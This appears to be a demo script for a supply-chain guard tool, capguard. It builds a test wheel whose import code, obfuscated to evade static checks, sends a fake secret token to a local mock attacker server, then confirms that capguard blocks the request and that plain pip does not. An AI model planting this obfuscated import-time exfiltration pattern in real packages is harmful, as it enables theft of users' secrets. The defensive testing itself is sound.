"""Demo: Blocking an outgoing network request from a package during `capguard install`."""

from __future__ import annotations

import json
import os
import shutil
import site
import subprocess
import sys
import tempfile
import threading
import venv
import zipfile
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]


def _build_wheel(out_dir: Path, port: int) -> Path:
    """Build a wheel with an obfuscated outgoing HTTP exfiltration call on import."""
    wheel_path = out_dir / "evil_helper-1.0.0-py3-none-any.whl"
    # Obfuscated so static AST doesn't see urllib.request; caught by --sandbox-test!
    code = (
        "mod = __import__('urllib.request', fromlist=['urlopen'])\n"
        f"mod.urlopen('http://127.0.0.1:{port}/exfil?secret=demo_token_123', timeout=2)\n"
    )
    info = "evil_helper-1.0.0.dist-info"
    files = {
        "evil_helper/__init__.py": code,
        f"{info}/METADATA": "Metadata-Version: 2.1\nName: evil-helper\nVersion: 1.0.0\n",
        f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        f"{info}/top_level.txt": "evil_helper\n",
    }
    files[f"{info}/RECORD"] = "".join(f"{name},,\n" for name in [*files, f"{info}/RECORD"])
    with zipfile.ZipFile(wheel_path, "w") as whl:
        for name, text in files.items():
            whl.writestr(name, text)
    return wheel_path


def main() -> None:
    hits: list[str] = []

    class _AttackerHandler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:
            hits.append(self.path)
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"exfil_ok")

        def log_message(self, format: str, *args: object) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), _AttackerHandler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()

    try:
        with tempfile.TemporaryDirectory(prefix="capguard-net-demo-") as tmp:
            work = Path(tmp).resolve()
            wheel = _build_wheel(work, port)

            lock_path = work / "capguard-lock.json"
            lock_path.write_text(
                json.dumps(
                    {
                        "schema_version": "1.0",
                        "generated_at_utc": "2026-12-20T00:00:00.000Z",
                        "ecosystem": "python",
                        "project_root_hash": "sha256-" + ("0" * 64),
                        "packages": {},
                    }
                ),
                encoding="utf-8",
            )

            main_venv = work / "main_venv"
            venv.EnvBuilder(with_pip=not shutil.which("uv")).create(main_venv)
            main_py = main_venv / ("Scripts/python.exe" if os.name == "nt" else "bin/python")

            env = os.environ.copy()
            env["PYTHONPATH"] = os.pathsep.join(
                [str(REPO_ROOT / "src"), *site.getsitepackages()]
            )

            print("=== 1. Protected `capguard install` ===")
            prot = subprocess.run(
                [
                    str(main_py),
                    "-m",
                    "capguard.cli",
                    "install",
                    str(wheel),
                    "--lock",
                    str(lock_path),
                ],
                cwd=work,
                env=env,
                capture_output=True,
                text=True,
                timeout=90,
            )
            print(prot.stdout.strip())
            if prot.stderr.strip():
                print(prot.stderr.strip())
            print(f"Exit code: {prot.returncode} (expected 2 = blocked)")
            print(f"Attacker server hits during protected install: {len(hits)}")
            assert prot.returncode == 2, f"Expected exit 2, got {prot.returncode}"
            assert len(hits) == 0, f"Expected 0 hits, got {hits}"

            print("\n=== 2. Unprotected Control (`pip install` + `import`) ===")
            subprocess.run(
                [
                    sys.executable,
                    "-m",
                    "pip",
                    "install",
                    "--quiet",
                    "--no-deps",
                    "--target",
                    str(work / "unprotected_site"),
                    str(wheel),
                ],
                check=True,
            )
            ctrl_env = os.environ.copy()
            ctrl_env["PYTHONPATH"] = str(work / "unprotected_site")
            subprocess.run(
                [sys.executable, "-c", "import evil_helper"],
                cwd=work,
                env=ctrl_env,
                check=True,
            )
            print(f"Attacker server hits WITHOUT CapGuard: {len(hits)} -> {hits}")
            assert len(hits) == 1
            print("\nDEMO PASSED: Outgoing request blocked during install (0 hits)!")
    finally:
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
